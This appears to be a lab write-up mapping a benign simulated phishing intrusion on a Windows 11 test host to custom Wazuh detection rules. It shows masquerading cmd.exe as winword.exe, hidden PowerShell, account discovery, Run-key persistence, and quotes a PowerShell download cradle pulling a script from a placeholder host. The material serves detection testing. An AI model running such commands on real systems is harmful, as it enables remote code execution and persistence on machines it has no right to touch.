# Attack Commands → Wazuh Detections

This is the exact, **benign** phishing-intrusion chain I executed on the victim
endpoint (`wrk-target`, Windows 11, isolated host-only lab). Every command is
harmless — the payloads are `Get-Date` and `calc.exe` — but each one produces the
*same native Windows telemetry a real intrusion would*, so the custom Wazuh rules
fire exactly as they would in production.

> ⚠️ **Lab use only.** These are run inside an isolated VirtualBox host-only
> network with no internet egress. Do not run them on any machine you don't own
> and control.

**Telemetry source:** native Windows logging — Event ID **4688** (process
creation *with command line*) and PowerShell **4104** (script-block logging).
**No Sysmon.** Wazuh decodes every 4688 as base rule **67027** ("A process was
created"), and each custom rule (`100100`–`100103`) is a child of 67027 that
inspects the `win.eventdata` fields.

---

## The chain at a glance

| Stage | Attacker goal | Command run | Rule fired | Level | MITRE |
|------:|---------------|-------------|:----------:|:-----:|-------|
| 1 | Execution (macro) | `winword.exe` → `powershell.exe` | **100100** | 12 | T1566.001, T1204.002, T1059.001 |
| 2 | Defense evasion | `powershell -nop -w hidden` | **100101** | 10 | T1059.001, T1027 |
| 3 | Discovery | `whoami`, `net user` | **100103** | 6 | T1082, T1033, T1087 |
| 4 | Persistence | `reg add ...\Run` | **100102** | 10 | T1547.001, T1053.005 |

---

## Stage 1 — Execution: "Word" spawns a command interpreter → rule 100100 (level 12)

```powershell
# Masquerade a shell as Microsoft Word (T1036), then have "Word" launch PowerShell
Copy-Item C:\Windows\System32\cmd.exe "$env:TEMP\winword.exe" -Force
Start-Process "$env:TEMP\winword.exe" -ArgumentList '/c powershell -NoProfile -Command Get-Date'
```

**What it simulates.** A user opens a phishing attachment and enables macros; the
Office process launches a shell. That parent→child relationship — an Office
binary spawning `powershell.exe`/`cmd.exe` — is one of the single strongest
phishing signals on an endpoint.

**Why it fires.** The copied `cmd.exe` is renamed `winword.exe`, so the 4688
event records `parentProcessName=...\winword.exe` and `newProcessName=...\cmd.exe`
→ `powershell.exe`. Rule 100100 matches both halves:

```xml
<field name="win.eventdata.parentProcessName" type="pcre2">(?i)(winword|excel|powerpnt|outlook|mspub)\.exe</field>
<field name="win.eventdata.newProcessName"    type="pcre2">(?i)(powershell|pwsh|cmd|wscript|cscript|mshta)\.exe</field>
```

The renamed binary is also the **masquerading (T1036)** evidence visible in the
alert's field table — `winword.exe` running out of `C:\Users\...\AppData\Local\Temp`
instead of the real Office install path is the tell.

---

## Stage 2 — Defense evasion: hidden, no-profile PowerShell → rule 100101 (level 10)

```powershell
powershell.exe -nop -w hidden -Command "Get-Date"
```

**What it simulates.** Droppers almost always launch PowerShell with flags that
hide it and skip the user profile: `-nop` (NoProfile), `-w hidden`
(WindowStyle Hidden). Rule 100101 also catches the other archetypal patterns the
same way — you'd see these in a real incident:

```powershell
# (archetypes the rule also detects — not run, shown to document the logic)
powershell -enc SQBFAFgA...            # base64-encoded command  (T1027)
powershell -Command "IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')"  # download cradle
```

**Why it fires.** The rule inspects the full command line captured by 4688:

```xml
<field name="win.eventdata.commandLine" type="pcre2">(?i)(-enc |-encodedcommand|downloadstring|invoke-expression|iex |-nop |-w hidden|-windowstyle hidden)</field>
```

My benign `-nop -w hidden` matches, proving the detection works without needing a
real encoded payload.

---

## Stage 3 — Discovery: host & account enumeration → rule 100103 (level 6)

```powershell
whoami
net user
```

**What it simulates.** Right after landing, an attacker orients themselves: who
am I, what accounts exist, what's the domain. Low severity on its own (admins run
these too) — the value is **correlation**: discovery firing seconds after a
100100 macro-execution alert tells a very different story than `whoami` on its own.

**Why it fires.**

```xml
<field name="win.eventdata.commandLine" type="pcre2">(?i)\b(whoami|systeminfo|net (user|group|localgroup)|ipconfig /all|nltest)\b</field>
```

---

## Stage 4 — Persistence: Run-key → rule 100102 (level 10)

```powershell
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v LabTest /d "calc.exe" /f
```

**What it simulates.** The attacker plants a `CurrentVersion\Run` registry value
so their payload relaunches at every logon — classic autostart persistence.

**Why it fires.**

```xml
<field name="win.eventdata.commandLine" type="pcre2">(?i)(reg.*add.*currentversion|schtasks.*create)</field>
```

> **Regex note (a bug I hit and fixed):** my first version used
> `reg(\.exe)? add.+currentversion`, which **failed** when 4688 logged the fully
> quoted path `"C:\WINDOWS\system32\reg.exe" add ...`. Loosening it to
> `reg.*add.*currentversion` matched the real logged command line. I verified the
> fix with `wazuh-logtest` before trusting it — a good reminder that detection
> rules must be tested against *actual* telemetry, not against what you assume the
> log looks like.

---

## Cleanup (run after the simulation)

```powershell
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v LabTest /f
Remove-Item "$env:TEMP\winword.exe" -Force
```

## Verifying in the dashboard

Search in **Threat Hunting / Discover**:

```
agent.name:wrk-target and rule.groups:phishing
```

All four rule IDs (`100100`, `100101`, `100102`, `100103`) should appear within a
few seconds of running `attack-simulation.ps1`, and the **MITRE ATT&CK** module
lights up with the mapped techniques. See [`INC-0001`](../investigations/INC-0001-report.md)
for the full investigation of this chain.
